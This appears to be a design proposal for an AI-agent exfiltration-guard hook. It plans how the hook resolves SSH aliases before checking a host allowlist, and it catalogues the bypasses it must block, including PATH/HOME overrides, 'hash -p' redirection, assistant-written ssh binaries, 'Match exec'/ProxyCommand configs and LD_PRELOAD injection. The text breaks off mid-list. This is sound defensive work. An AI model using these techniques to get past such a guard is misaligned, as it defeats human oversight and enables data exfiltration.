---
status: proposed
created: 2026-11-27
closed:
tracker: [7f7b02cb-0001-460e-82d0-35e6cdba4486]
---

# Exfiltration guard: resolve SSH config aliases before checking the host allowlist

**Tracker task:** `7f7b02cb-0001-460e-82d0-35e6cdba4486` — "Exfiltration guard: resolve SSH config aliases before checking the host allowlist"
**Release:** the in-development release named by the root `pom.xml` `<version>` (do not pin a number here — it changes every release).

## Motivation

The exfiltration guard permits ssh/scp/sftp/rsync only to hosts named in
`.claude/hooks/exfil-allowlist.txt` (the `[lab-hosts]` section). It matches the
**literal destination token** against that allowlist. But an SSH config alias is
not the host it names: a node whose `~/.ssh/config` defines `Host amd-halo-ci`
with `HostName amd-halo` is, to ssh, a reference to the allowlisted lab host —
yet the guard sees the string `amd-halo-ci`, finds no allowlist entry for it, and
blocks `ssh amd-halo-ci`.

This was reported as harness feedback by the agent on
`project/task-20261029-080142` (PR #781): the alias was the node's standard way
to reach an allowlisted Linux box, and the block prevented that agent from
reproducing a Linux-only CI crash. The guard's intended posture — permissive for
machines the owner controls and has allowlisted — is defeated by an alias that is
only cosmetic indirection to one of those very machines.

The fix is to resolve the destination the way ssh itself does, through
`ssh -G <alias>`, before matching the allowlist, while preserving fail-closed
behaviour: an alias that resolves to a non-allowlisted host, or that jumps/proxies
through one, is still blocked, and only a *genuinely absent* config chain (or an
`ssh -G` failure on a bare destination when that chain is absent), or a command
the resolver must not resolve at all (a path-qualified or untrusted `ssh`, a
`sudo`/`doas` wrapper), falls back to today's literal match, so the change cannot become more permissive by accident. (Several conditions deliberately *block* rather than
fall back — a config carrying a command-executing directive, a config present but
unreadable/unparseable, a config the same line rewrites, a jump chain that
exhausts its bound, and a `HOME`/`PATH`-overriding or untrusted environment — see
the resolver steps below.)

## Scope

A change to `.claude/hooks` (production code, tests) and a short note in the
guard's design doc, **plus two mandatory CI-protection registrations** that are
not production code but are a required part of the same change (items 4a–4b
below; the registration is also stated as a firm Dependency). Concretely:

1. **`.claude/hooks/lib/exfil_bash_network.py`** — in `_check_ssh_family` (now
   called with the command's captured `env`), resolve each ssh-family destination
   host through `ssh -G` before the existing `_require_lab` allowlist match,
   considering the resolved `hostname`, `proxyjump` and `proxycommand`, subject to
   the env-override refusal (command-scoped *and* set — assigned or exported —
   earlier on the same line, and after a `source`/`.` or an `eval`), the trusted-binary rule
   (never run a path-qualified or non-system `ssh`), the pre-`ssh -G` config scan
   (which locates the per-user config via the passwd home and *blocks* a config
   that can execute commands or that it cannot fully read/parse, rather than
   resolving it), the per-program `-o`/`-F` forwarding contract (nothing
   forwarded for rsync; a jump hop forwards none of the target's `-o`), running
   `ssh -G` in the command's effective working
   directory, and the bounded ProxyJump depth/cycle policy. Fold the `-J`
   jump hops into this same resolve-then-require pass (removing the immediate per-hop
   `_require_lab` call) so a jump-host alias is resolved too. Add `KnownHostsCommand`
   to the refused command-executing `-o` regex, and refuse the hostname-
   canonicalization keys (`CanonicalizeHostname` ≠ `no`, `CanonicalDomains`,
   `CanonicalizePermittedCNAMEs`) on the command line and in the config scan, so the
   resolver's own `ssh -G` performs no canonicalization DNS lookup. Refuse the
   provider keys (`PKCS11Provider`, `SecurityKeyProvider`) on the command line and
   in the config scan too, so a resolved alias cannot make the real ssh load an
   attacker-named shared library. Fall back to the current literal
   match **only** in the narrow cases of the failure-mode contract table: a
   path-qualified or untrusted resolver `ssh` (including an ssh-family name whose
   lookup a preceding `hash` builtin redefined), a privilege-changing wrapper, a
   genuinely absent config chain, or an `ssh -G` failure for a bare destination
   with no host/config-selecting override *and* a genuinely absent config chain.
   Every other condition blocks outright — among them an `ssh -G` failure when the
   command carries `-F`/`-l`/`user@`/a host-selecting `-o` or a reachable config
   exists, a config carrying a command-executing directive, a config present but
   not fully readable/parseable, and an unresolved jump hop (depth/cycle/invocation
   cap). The table, not this summary, is the contract.
   **`.claude/hooks/lib/exfil_bash_dispatch.py`** — pass `env` to
   `_check_ssh_family`, and track the names set (assigned or exported) earlier on
   the command line (next to the existing `cd` tracking) on the `BashContext` so
   the step-1 refusal sees `PATH=/tmp; ssh …`, `export HOME=…; ssh …`,
   `source env.sh; ssh …` and `eval 'PATH=/tmp'; ssh …`, and the ssh-family names a preceding `hash` builtin
   redefines so the resolver takes the literal fallback (see "Preceding HOME/PATH
   assignments").
   **`.claude/hooks/lib/exfil_bash_lex.py`** — receives the `SYSTEM_PREFIXES`
   tuple and the `shutil_which` wrapper moved down from `exfil_bash_dispatch.py`,
   so the resolver in the network module can read the one trusted-binary seam
   without importing the dispatcher (which already imports the network module);
   and — for the quote-aware command-line `-F` tilde contract of step 3 — gains
   a token-metadata path so `_tokenize` records each token's tilde-expansion
   state (whether the shell expanded a leading `~`, not merely whether the token
   was quoted — today it runs POSIX `shlex`, which drops quotes entirely). See "Module dependency
   direction" and "Command-line `-F` tilde and the lexer" for both, including the
   fail-closed alternative to the lexer change.
2. **A new sibling test module** `.claude/hooks/lib/test_exfiltration_guard_ssh_alias.py`,
   built on the shared `GuardFixture` imported from
   `test_exfiltration_guard_check.py`, covering every case in Success criteria:
   alias-to-allowlisted (allowed), alias-to-non-allowlisted (blocked), ProxyJump to
   a non-allowlisted host (blocked), ProxyCommand alias (blocked), `-J` jump-host
   alias resolving to an allowlisted host (allowed) and to a non-allowlisted host
   (blocked), `-o HostName=` override in both attached and separate spellings and
   `-F`/`-Ffile` (blocked), a relative `-F` after a `cd` (resolved in the
   command's directory), `HOME=`/`PATH=` environment overrides leading, set
   (assigned or exported) earlier on the line, and after a `source`/`.` or an
   `eval` that could set them
   (blocked), a path-qualified ssh executable (not run by the resolver), rsync's
   own `-F`/`-o` switches (not forwarded), a jump hop that does **not** inherit
   the target's `-o HostName=` (so a target override cannot clear a
   non-allowlisted hop), `Match exec`/`ProxyCommand` config detection blocking
   the command — for both a cosmetic alias and an allowlisted-literal token —
   with a sentinel proving no execution, a config that is present but
   unparseable (blocked, not literal fallback), a config the chain writes
   earlier on the same line (blocked), ProxyJump cycle/depth exhaustion
   (blocked), a user-qualified destination whose `Match user` route is
   non-allowlisted (blocked), a loader/helper environment override
   (`LD_PRELOAD`/`SSH_ASKPASS`, blocked), hostname canonicalization refused on the
   command line (`-o CanonicalizeHostname=yes -o CanonicalDomains=`) and detected
   in the config scan (both blocked, no `ssh -G` run), a provider option refused
   on the command line (`-o PKCS11Provider=`/`-o SecurityKeyProvider=`) and
   detected in the config scan (both blocked, no library loaded), a `-J` value in
   the remote-command region still reaching the literal `_require_lab` (blocked on
   the resolved destination, not on a skipped hop), an over-broad `Include`
   exceeding the scan's breadth caps (blocked), a resolution failure carrying a
   host/config-selecting override (blocked), an `env -u` of a refused name
   (blocked), the ssh command's own redirection into the config chain and an
   earlier `scp`/`rsync` writing into it (blocked), a user-qualified
   `scp://`/`sftp://` URI (user preserved), a `sudo`/`doas` wrapper (not
   resolved; literal-matched), and literal fallback only on a
   bare-destination resolution failure or an absent
   config chain — each for `ssh`, `scp` and `rsync`-over-ssh.
3. **`docs/internals/exfiltration-guard.md`** — one or two sentences recording
   that ssh-family destinations are resolved through `ssh -G` before the allowlist
   match (the doc currently states only that ssh-family handling lives in
   `exfil_bash_network.py`).
4. **Two CI-protection registrations (not production code, but required).** The
   new test module must be added to the guard's integrity lists, or a later branch
   could weaken the alias regression tests unnoticed. These files are under the
   CI-file lock, so this registration lands on a `ci/...` branch (or with the
   owner's signed bypass); the implementation is **incomplete** until it does. See
   the matching firm Dependency for the full rationale.
   - **4a. `tools/ci/agent-protection/verify-exfiltration-guard.sh`** — add
     `test_exfiltration_guard_ssh_alias.py` to `GUARD_FILES`.
   - **4b. `.github/workflows/analysis.yaml`** — add
     `test_exfiltration_guard_ssh_alias.py` to the `PROTECTED_FILES` list of the
     "Check for enforcement infrastructure tampering" step.

Out of scope (and why):

- The curl/wget URL path, raw-socket tools (`nc`/`socat`/…), probe tools and the
  `git push`/`gh` host checks. None of them resolve a destination through SSH
  config, so alias resolution does not apply; touching them would widen the change
  beyond the task.
- The allowlist file format and its `[lab-hosts]`/`[git-remotes]`/`[ar-servers]`
  sections. Unchanged — aliases are resolved *to* hosts that are then matched by
  the existing `Allowlist.is_lab_host`.

## Approach

### Where the behaviour belongs

`_check_ssh_family(prog, argv, ctx)` in `exfil_bash_network.py` is the single place
that turns an ssh/scp/sftp/rsync command into a list of destination hosts and
calls `_require_lab(host, prog, ctx)` on each. The alias resolution belongs here,
as a transform applied to each collected host immediately before `_require_lab`.
`_require_lab` and `Allowlist.is_lab_host` stay exactly as they are — they keep
deciding whether a *hostname* is allowlisted; the new step only changes what
hostname they are asked about.

The guard already shells out to a trusted binary (the `Git` wrapper runs
`subprocess.run(["git", …])` with a timeout and converts every failure to a
block). The alias resolver follows the same shape with `ssh -G`.

**Module dependency direction (review follow-up).** The resolver lives in
`exfil_bash_network.py`, but the trusted-binary seam it needs — the
`SYSTEM_PREFIXES` prefix tuple and the `shutil_which` indirection — lives today
in `exfil_bash_dispatch.py`, and the dependency edge already runs the other way:
`exfil_bash_dispatch.py` imports `_check_ssh_family` (and the rest of the
network checks) from `exfil_bash_network.py`, while `exfil_bash_network.py`
imports only from `exfil_bash_lex.py`. Importing `SYSTEM_PREFIXES`/`shutil_which`
back into the resolver would therefore create a circular import
(`network → dispatch → network`), and copying them into the network module
would let the trust rule and its test seam drift between two definitions. So
this change first **moves `SYSTEM_PREFIXES` and the `shutil_which` wrapper down
into `exfil_bash_lex.py`** — the lowest-level module, which both
`exfil_bash_network.py` and `exfil_bash_dispatch.py` already import — and
`exfil_bash_dispatch._check_program_file` reads them from there unchanged. The
resolver then reads the same single definitions from `exfil_bash_lex`, adding no
edge from network to dispatch. The trusted-location test seam (a test that adds
the fixture directory to the trusted prefixes, or redirects `shutil_which` to a
fake `ssh`) patches the one `exfil_bash_lex` name both call sites now share, so
the two cannot diverge. This relocation is a required, low-risk part of the
change and is named in Scope item 1.

### The resolver

Add a module-private helper, resolving one destination token:

```
def _resolve_ssh_destination(token, options, env, prog, ctx) -> list[str]:
    """Hosts the allowlist must clear for this destination: the resolved
    HostName plus any ProxyJump hop.

    Returns [token] (literal fallback) ONLY in the narrow cases where
    the literal token is provably the effective destination or no resolution
    could faithfully run: the resolver's ssh is path-qualified or outside
    SYSTEM_PREFIXES, or (scp/sftp) their compiled-in ssh helper cannot be
    found exactly once, validated as the ssh installed beside the scp/sftp
    binary, and trusted, or the invocation bypasses ssh (sftp -S/-D)
    (step 2); the resolving binary's system config path cannot be determined
    (step 3); a uid-changing wrapper (sudo/doas) was stripped,
    so the invoking user's config is not the one the command reads
    ("Privilege-changing wrappers"); the config chain is genuinely absent (step 3);
    or a bare destination with no host/config-selecting override fails ssh -G
    while the config chain is genuinely absent (step 4). Every other
    unsafe-or-uncertain condition RAISES _GuardError (block) — it does not
    return [token] — because returning the literal would clear an allowlisted
    token the resolver never actually resolved. The complete mapping of each
    condition to "block" or "literal fallback" is the failure-mode contract
    table below; this helper must implement that table, not this summary."""
```

The docstring deliberately states only the literal-fallback cases and
defers every blocking case to the failure-mode table: the earlier draft's "or
`[token]` unchanged if `ssh -G` cannot be run safely or cannot resolve it"
read as though *any* unsafe or unresolved case returns the literal, which would
reintroduce the allowlisted-literal bypass the step-3 scan and the step-4/5
block rules exist to close. An implementer must treat the table — not a
one-line paraphrase — as the contract.

Behaviour, in order:

1. **Refuse a config/binary-selecting command-scoped environment override
   (thread #2).** `_check_ssh_family` is now called with the command's captured
   leading `VAR=value` assignments (`env`, see "Command-scoped environment"
   below). Before any resolution, if `env` assigns `HOME` or `PATH`, or any of
   the process-altering loader/helper variables listed below, raise a
   block. `PATH` changes *which* `ssh` binary the shell runs, so running
   `ssh -G` under the hook's own `PATH` (or under an attacker-chosen `PATH`)
   would resolve through a different program than the real command — the latter
   being exactly the command-execution path thread #3 closes. `HOME` is refused
   as belt-and-braces: OpenSSH does **not** read the per-user config from
   `$HOME` — it builds the path from the passwd-database home directory and
   expands `~` the same way (step 3) — so a command-scoped `HOME=` does not in
   fact redirect ssh's config, but a non-standard build or a `~`-dependent code
   path could, and refusing it costs nothing. The same refusal covers the
   loader and local-helper variables that alter the `ssh` *process* rather than
   its arguments — `LD_PRELOAD`, `LD_LIBRARY_PATH`, `LD_AUDIT`,
   `DYLD_INSERT_LIBRARIES`, `DYLD_LIBRARY_PATH`, `SSH_ASKPASS` and its enabling
   `SSH_ASKPASS_REQUIRE`: each can inject code into the real `ssh`, or make it
   spawn a local helper, while the resolver's `ssh -G` (run without them)
   cannot reflect that difference, so the resolved host would not describe what
   the real command does. Refuse the whole set; see the full list and its test
   coverage under "Command-scoped environment". Fail closed: refuse rather than
   resolve. (This mirrors the existing refusal of rsync transport env.) The
   same refusal applies when `HOME` or `PATH` was **set earlier on the same
   command line** — assigned (`PATH=/tmp; ssh amd-halo`) or exported
   (`export HOME=/tmp/evil; ssh amd-halo`) — see "Preceding HOME/PATH
   assignments" below; the leading-assignment capture alone cannot see those
   forms. This is a one-time gate on the original command, evaluated before the
   first resolution, not a per-hop check.
2. **Locate a trusted ssh, and only ever run that one.** The dispatcher picks the
   ssh-family branch from `os.path.basename(argv[0])`, so `/tmp/ssh amd-halo` or
   `./ssh amd-halo` reaches `_check_ssh_family` even though the program that will
   run is not the `ssh` on `PATH`. The resolver therefore:
   - when `argv[0]` is path-qualified (contains `/`), does **not** resolve and
     returns `[token]` (literal fallback). It must never execute the named file:
     running an assistant-chosen `/tmp/ssh -G` would itself be the command
     execution step 3 exists to prevent, and resolving through the system `ssh`
     instead would base the decision on a different program than the one allowed.
     (That a path-qualified ssh-family program is not scanned at all today is a
     pre-existing gap, tracked separately as tracker task
     `dfed2140-25dc-4290-b718-b41d0561236b`.)
   - otherwise locates `ssh` with `shutil.which("ssh")` and requires its
     `os.path.realpath` to lie under the shared `SYSTEM_PREFIXES` (relocated to
     `exfil_bash_lex.py` so the resolver can read it without a circular import —
     see "Module dependency direction" — the same trust rule
     `_check_program_file` uses).
     If ssh is absent, or resolves outside those prefixes (an assistant-writable
     `~/bin/ssh` early on the profile's `PATH`), return `[token]` (literal
     fallback) — the resolver never executes a non-system ssh.
   - **when the ssh-family name's command lookup has been redefined by the shell's
     hash table, does not resolve and returns `[token]` (literal fallback).**
     `shutil.which("ssh")` consults `PATH`; it does **not** see Bash's command
     hash, which is internal to the shell and invisible to a Python subprocess.
     So `hash -p /tmp/ssh ssh; ssh amd-halo-ci` leaves the token a bare `ssh` and
     `PATH` unchanged while the real command runs `/tmp/ssh` — and without this
     rule the resolver would inspect the system `ssh`, resolve `amd-halo-ci` to an
     allowlisted host, and **newly allow** a command the base branch blocks, while
     the assistant-chosen `/tmp/ssh` actually runs. The preceding-state tracker
     (see "Preceding HOME/PATH assignments") therefore also records a `hash`
     builtin earlier on the line that targets an ssh-family name — `hash -p <path>
     <name>` redefines its lookup, and `hash -r`/`hash -d <name>` clears it — and
     any such redefinition (or a `hash` operand the dispatcher cannot parse
     confidently) marks that name's lookup as untrusted, so the resolver
     literal-matches instead of resolving. Literal fallback is safe: it is the
     base branch's decision (`ssh amd-halo-ci` → the literal `amd-halo-ci`, not an
     allowlisted name → blocked), so no destination the base branch blocks is
     newly allowed. Which binary the shell ultimately runs for a *bare* name is
     the same pre-existing family-executable gap as above (Open question #2); this
     rule only prevents resolution from laundering a hashed redirection into an
     allow.
   - **for scp and sftp, resolves with the ssh helper *they* spawn, not the `ssh`
     on `PATH` (review follow-up).** scp and sftp do not look `ssh` up on
     `PATH`; they exec a helper path compiled into the binary (OpenSSH's
     `_PATH_SSH_PROGRAM`, `/usr/bin/ssh` in a stock build). An earlier draft
     resolved them with `shutil.which("ssh")` and claimed the two read "the same
     config chain", but that does not hold across trusted installations: on a
     macOS node with Homebrew OpenSSH first on `PATH`, `which ssh` is
     `/opt/homebrew/bin/ssh` (system config under `/opt/homebrew/etc/ssh/`) while
     `/usr/bin/scp` spawns `/usr/bin/ssh` (system config `/etc/ssh/ssh_config`),
     and the two versions may also differ in `Match`/`Include` semantics. An alias
     could then resolve to an allowlisted host through one ssh while the real scp
     connects through the other. So for scp/sftp the resolver first requires the
     scp/sftp binary itself (located with `shutil_which`) to be trusted under
     `SYSTEM_PREFIXES`, then reads its helper path **statically** — a byte search
     of that binary for the absolute NUL-terminated string ending in `/ssh` that
     the build embeds; nothing is executed — and resolves with that helper,
     but only when the candidate is **positively validated**, not merely unique
     (review follow-up): exactly one such string is found, it names an existing
     file whose realpath lies under `SYSTEM_PREFIXES`, **and** that realpath equals
     the realpath of the `ssh` installed beside the scp/sftp binary (the `ssh` in
     the directory of the scp/sftp binary's own realpath). OpenSSH's build sets
     `_PATH_SSH_PROGRAM` to `$(bindir)/ssh`, so a stock `/usr/bin/scp` must name
     `/usr/bin/ssh` and a Homebrew `scp` its own Cellar `bin/ssh`. Uniqueness alone
     is not proof: an unrelated embedded string can be the only `/ssh` candidate
     while the real helper path is stored in a form the search misses, and the
     resolver would then run `ssh -G` through a binary the command never uses.
     Zero or several candidates, a candidate that is not the sibling `ssh`, a
     missing helper, or an untrusted one means the resolver cannot prove which ssh
     the real client runs, so it returns `[token]` (literal fallback, the base branch's
     decision; no `ssh -G` runs). rsync is different: it execs its remote shell
     (`ssh` by default) through `PATH`, so for rsync `shutil.which("ssh")` *is* the
     program rsync runs and the `PATH` rule above applies unchanged.
   - **never resolves when the scp/sftp invocation replaces or bypasses ssh.**
     `scp -S <program>` is already refused. `sftp -S <program>` substitutes the
     transport the same way, and `sftp -D <server_path>` (and `scp -D` where the
     installed scp supports it) connects to a local server program with no ssh at
     all, so `ssh -G` describes a connection the command never makes. On the base
     branch these are literal-matched (`sftp -S /tmp/x amd-halo-ci` is blocked
     because the alias is not allowlisted); resolving them would **newly allow**
     the alias while `/tmp/x` runs. The resolver therefore returns `[token]` for
     them (literal fallback). Refusing them outright, as `scp -S` is, would also
     close the pre-existing allowlisted-literal case (`sftp -S /tmp/x amd-halo`,
     allowed today); see Open question #10.

   **Known gap — the family executable the command will run is not itself
   validated.** The trusted-ssh rule above
   governs only the `ssh` the *resolver* runs for `ssh -G`; it does not validate
   the `ssh`/`scp`/`sftp`/`rsync` the *shell* will run. When the resolver
   refuses to run a non-system ssh and falls back to the literal match, an
   otherwise-allowlisted destination (`ssh amd-halo`) is still **allowed** even
   though the `ssh` first on `PATH` may be an assistant-writable binary that
   sends data anywhere. This is **not a regression** — it is exactly today's
   behaviour on the base branch, where the guard always literal-matches and
   never inspects which ssh-family binary `PATH` selects — and it is independent
   of alias resolution, so this plan does not change it. Making it fail closed
   (validating the family executable against `SYSTEM_PREFIXES` and blocking an
   untrusted one, rather than literal-matching) is a separate, broader guard
   change tracked as task `8a5be352-003a-4c2c-955d-5e913f4ca625` (the bare-name
   case) and `dfed2140-25dc-4290-b718-b41d0561236b` (the path-qualified case);
   whether to fold it into this change is an Open question for the approver.
   The prose under "Why this is not a new exfiltration vector" is scoped
   accordingly — it claims only that resolution adds no *new* vector, not that
   it closes this pre-existing one.
3. **Refuse to run `ssh -G` on a config that can execute a command during
   resolution (thread #3 — the `Match exec` mitigation).** The directives split
   into two execution risks, and the scan rejects both:
   - `Match exec "<command>"` is evaluated by `ssh -G` **itself**: `ssh -G`
     processes `Match` blocks while it builds the effective config, runs the
     `exec` predicate's command to decide whether the block applies, and there
     is no `ssh -G` flag that evaluates `Match` without its `exec` predicate. A
     config carrying `Match exec` would therefore make the *resolver's* `ssh -G`
     call run an assistant-controlled command — the risk the pre-scan exists to
     prevent.
   - `ProxyCommand`, `LocalCommand` and `KnownHostsCommand` are **not** run by
     `ssh -G`: it reports configuration without starting a session or doing a
     host-key lookup, so `ProxyCommand`/`LocalCommand` (which run on connect,
     the latter only with `PermitLocalCommand`) and `KnownHostsCommand` (which
     runs during host-key verification) are never invoked by resolution. They
     are rejected anyway because the **real** `ssh`/`scp`/`sftp`/`rsync`
     invocation would honour them — executing a local command or routing through
     an endpoint the guard never checks — so allowing the command on a resolved
     host would still leave that execution/routing path open.
   So before invoking `ssh -G`, statically scan the **effective** config
   text — exactly the files OpenSSH reads for this invocation, selected the way
   ssh selects them, not all possible roots unconditionally. A command-line
   `-F <file>` **replaces the default per-user config and suppresses the
   system-wide config**: `ssh -F file` reads `file` as the per-user config and
   ignores both `~/.ssh/config` and the system config (`ssh_config(5)`), so when
   a `-F` is present the scan root is that `-F` file alone. When no `-F` is
   present, the roots are the default per-user `~/.ssh/config` **and** the system
   config **of the exact ssh the resolver will run** (see "The system config
   path" below; `/etc/ssh/ssh_config` only for a build that compiles that path
   in). Scanning the system config (or the default `~/.ssh/config`) while a `-F`
   is present would read a file `ssh -G -F file` never reads and could raise a
   false block for a directive outside the effective chain — the plan describes
   this as an *exact* effective-chain scan, so the root selection must mirror
   OpenSSH rather than union all three. From whichever roots apply, follow every
   file reachable through
   their `Include` directives (absolute paths and ones
   relative to `~/.ssh` or the system config's directory alike — to a bounded depth, expanding
   `~` and globs, and bounded in **breadth** as well as depth: the total number
   of files included across the chain, the total bytes read, and the number of
   paths a single `Include` glob may match are each capped by a named constant —
   `_MAX_INCLUDE_FILES`, `_MAX_INCLUDE_BYTES` and `_MAX_INCLUDE_GLOB_MATCHES`,
   alongside the depth cap — so an assistant-controlled `Include /**`, or a glob
   over a very large tree, cannot make the scan enumerate and read an unbounded
   number of files before `ssh -G` ever runs; exceeding any cap is content
   uncertainty and **blocks**, per the second scan outcome below) — for any
   command-executing directive. **The glob-match cap must be enforced *during* an
   abortable, lazy traversal, not by counting a fully materialised match set
   (review follow-up).** A plain `glob.glob(pattern)` — and in particular a
   recursive `glob.glob(pattern, recursive=True)` on a `**` pattern — walks and
   materialises the entire match set before returning, so counting its length
   afterwards has already incurred the unbounded directory I/O and memory the cap
   is meant to prevent. So the scanner must (a) never expand a pattern
   recursively — OpenSSH's `Include` globbing is non-recursive `fnmatch`-style, so
   a literal `**` segment is treated as the ordinary (non-recursive) glob OpenSSH
   applies, and a pattern the scanner cannot bound this way is content uncertainty
   that **blocks** — and (b) consume the match stream lazily (`glob.iglob`, or an
   equivalent `os.scandir` walk), aborting and blocking the instant the running
   count would exceed `_MAX_INCLUDE_GLOB_MATCHES` or the bytes/files caps, rather
   than building the full list first. An absolute glob rooted at or above a
   filesystem root (`/**`, `/*`) whose bounded traversal cannot be guaranteed is
   rejected up front as content uncertainty (**block**), not expanded. The caps
   then bound the actual work, not merely the result. **The per-user config
   must be located exactly as OpenSSH locates it: from the passwd-database home
   directory (`pwd.getpwuid(os.getuid()).pw_dir`), not from `$HOME`, and `~`
   must expand to that same passwd home.** OpenSSH builds the default user
   config path and performs `~` expansion through `getpwuid(getuid())`, so the
   `ssh -G` the resolver spawns reads `<pw_dir>/.ssh/config` regardless of what
   `$HOME` the hook (or the command) sets. If the scan followed `$HOME` while
   `ssh -G` read `pw_dir`, a sandbox or an inherited `HOME` that differs from
   `pw_dir` would make the scan read one file while ssh reads another — the
   scan could miss a `Match exec` that `ssh -G` then honours. Reading `pw_dir`
   keeps the scanned file and the file `ssh -G` reads identical; the step-1
   `HOME=` refusal is belt-and-braces on top of this, not what makes the two
   match. If `getpwuid(getuid())` cannot be resolved (no passwd entry for the
   uid), the scan cannot prove where ssh will read its config, so it blocks
   (fail closed) rather than guessing from `$HOME`. That passwd-home `~`
   expansion is reserved for the paths **OpenSSH itself** expands — the default
   per-user config path above and a `~`/`~user` or `%d` token appearing **inside
   a config file** (an `Include` directive) — because OpenSSH performs that
   expansion through `getpwuid`. It must **not** be applied to the `~` in a
   *command-line* `-F` path, which a different layer expands: an unquoted leading
   `~`/`~user` in `-F ~/.ssh/config` is tilde-expanded by the **shell**, using the
   shell's `$HOME` (`~user` via that user's passwd entry), before `ssh` ever
   starts — so `ssh` receives an already-absolute path. A `-F` value whose leading
   `~` the shell did **not** expand — because it was quoted (`-F '~/.ssh/config'`),
   backslash-escaped (`-F \~/.ssh/config`), or in a partially-quoted spelling that
   leaves the `~` out of expansion position — reaches `ssh` with the `~` intact for
   OpenSSH to expand via the passwd home. The scanner must therefore reproduce the
   layer the shell's actual tilde-expansion selects — **which requires the lexer to
   record each token's tilde-expansion state (whether the shell expanded the
   leading `~`), not merely a quoting bit; today's POSIX `shlex` tokeniser drops
   quotes, so the spellings are
   indistinguishable at the token level. See "Command-line `-F` tilde and the
   lexer" for the token-metadata change this needs and the fail-closed
   alternative.** With that metadata: a shell-expanded
   command-line `-F` tilde uses the command's inherited `HOME` — which step 1
   guarantees is unmodified on the line, so it is the same value bash used, and an
   unset `HOME` falls back to the passwd home exactly as bash does — while a
   `~` the shell left intact uses the passwd home. If the scanner expanded a command-line `-F ~/...` via
   the passwd home unconditionally, an inherited `HOME` differing from `pw_dir`
   would again make it scan one file while the real `ssh` reads another. Other
   paths are resolved the way ssh resolves them, not relative to the hook process:
   a relative `-F` path is relative to the **command's effective working directory**
   (`ctx.command_cwd`, which already tracks a `cd` earlier on the line; when it is
   unknown, `ctx.require_cwd` blocks, as it does for every other cwd-dependent
   check), while a relative `Include` path is relative to `~/.ssh` when it appears
   in a user config (including a `-F` file) and to the system config's directory
   (`/etc/ssh` in a stock build; the directory of the derived system config
   path in general) when it appears in the system config — per `ssh_config(5)`,
   *not* relative to the cwd.

   **The system config path (review follow-up).** The system-wide client config
   is not universally `/etc/ssh/ssh_config`: OpenSSH compiles the path in
   (`_PATH_HOST_CONFIG_FILE`, under the build's `SSHDIR`), so Homebrew's OpenSSH
   reads `/opt/homebrew/etc/ssh/ssh_config`, MacPorts' reads under `/opt/local/etc/`,
   and a distribution may configure another `sysconfdir`. A scanner that inspected
   only the literal `/etc/ssh/ssh_config` would leave a `Match exec`, `ProxyCommand`
   or `HostName` in the compiled-in file outside the scan while `ssh -G` honours it.
   So the scanner derives the path from the **exact binary the resolver will run**
   (step 2's trusted `ssh`, or the scp/sftp helper): it reads that binary
   statically — a byte search for the NUL-terminated absolute string ending in
   `/ssh_config` the build embeds; nothing is executed — and requires the result
   to be **positively validated**, not merely unique (review follow-up). Exactly
   one candidate must be found, **and** it must equal the system config path that
   a named table, `_KNOWN_SSH_SYSCONF`, gives for the install prefix of the
   binary's realpath. The starting entries are `/usr/` → `/etc/ssh/ssh_config`,
   `/opt/homebrew/` → `/opt/homebrew/etc/ssh/ssh_config` and `/opt/local/` →
   `/opt/local/etc/ssh/ssh_config`, each to be confirmed against the lab nodes'
   binaries before implementation (Open question #10). The binary scan then only
   confirms that the build matches the table. The table is what makes the path
   known, because uniqueness proves nothing. An unrelated string such as a
   documentation path can be the only `/ssh_config` candidate while the real path
   is stored in a form the search misses. A scanner that trusted it would clear
   the wrong file, and `ssh -G` would then read the real, unscanned one and
   execute any `Match exec` in it. That is the exact failure the scan exists to
   prevent, and it is not fail-closed. The confirmation is not independent proof,
   either. Suppose a node's real compiled path is stored in a form the search
   misses, and an unrelated string equals the table's entry. The scan then
   accepts a path the binary does not use. That can only happen when the table
   is wrong for that node, so confirming each table entry against the lab
   nodes' binaries is a hard prerequisite (see Dependencies and Open question
   #10). So when the binary's prefix has no table
   entry, when no candidate or several are found, or when the one candidate
   differs from the table's path, the path is not proven. The resolver then
   returns `[token]` (literal fallback, no `ssh -G` runs) instead of scanning a
   guessed file. A validated path whose file does not exist is an absent system
   config, as on a node with no `/etc/ssh/ssh_config` today. The per-user
   path needs no derivation: `~/.ssh/config` (`_PATH_SSH_USER_CONFFILE`) is
   relative to the passwd home in every build. A test drives the derivation with
   fake binaries embedding the table's path, a table-matching non-default path
   whose file carries a `Match exec` (blocked, sentinel not created), no or two
   candidates, and a sole candidate that differs from the table's path while the
   table's file carries a `Match exec` (literal fallback, sentinel not created).
   OpenSSH additionally expands `%`-tokens (for example `%d` for the home
   directory) and `${ENV}` environment references in `Include` and `-F` paths —
   both keywords are in `ssh_config(5)`'s token and environment-variable lists —
   which the static scanner does **not** reproduce. An `Include`/`-F` path
   carrying a `%`-token or a `${…}` reference is therefore treated as content
   uncertainty and **blocks** (the second scan outcome below); it must not be
   mistaken for a glob that matched nothing and fall through to literal
   fallback, which would let an allowlisted-literal token slip past a config
   file the scanner could not locate. (A command-line `-F` value carrying an
   unquoted `$VAR`/`${…}` the shell would expand is likewise treated as content
   uncertainty and blocks, since the scanner does not reproduce shell parameter
   expansion.) The command-executing
   directives are: `Match exec`,
   `ProxyCommand` (not `none`), `LocalCommand`, `PermitLocalCommand yes` and
   `KnownHostsCommand`. The scan blocks on one further group that is **not**
   command-executing but makes `ssh -G` itself perform network I/O —
   `CanonicalizeHostname` set to other than `no`, and
   `CanonicalDomains`/`CanonicalizePermittedCNAMEs` — because OpenSSH canonicalizes
   the hostname (a DNS lookup per `CanonicalDomains` suffix) before `ssh -G` dumps
   the config, so a config enabling canonicalization would make the resolver's own
   `ssh -G` query an attacker-chosen domain (see the canonicalization exception
   under "Faithful resolution"). It blocks on a further group that neither executes
   a command nor performs resolution-time network I/O but makes the *real*
   connection load attacker-named code — `PKCS11Provider` and
   `SecurityKeyProvider` — because the real ssh `dlopen`s the named library while
   `ssh -G` does not, so a config setting them would leave resolution unaware of a
   local-code-execution path (see the provider-options rejection under "Faithful
   resolution"). The scan has three outcomes — a detected directive
   blocks, any content uncertainty blocks, and only a genuinely absent config
   chain falls back to the literal match — because returning `[token]` is
   **not** safe unless the chain is proven to hold nothing:
   - **A command-executing directive is detected in a readable config → raise a
     block.** Returning `[token]` here would be a bypass: if the destination
     token is itself an allowlisted name (`ssh amd-halo` with a `Match exec` or
     `ProxyCommand` in `~/.ssh/config`), literal fallback makes `_require_lab`
     succeed and the command is *allowed* while its config still carries the
     execution/routing directive the real `ssh` would honour. So a detected
     directive fails closed by blocking outright, independent of whether the
     token is itself allowlisted.
   - **A reachable config file exists but cannot be fully read or confidently
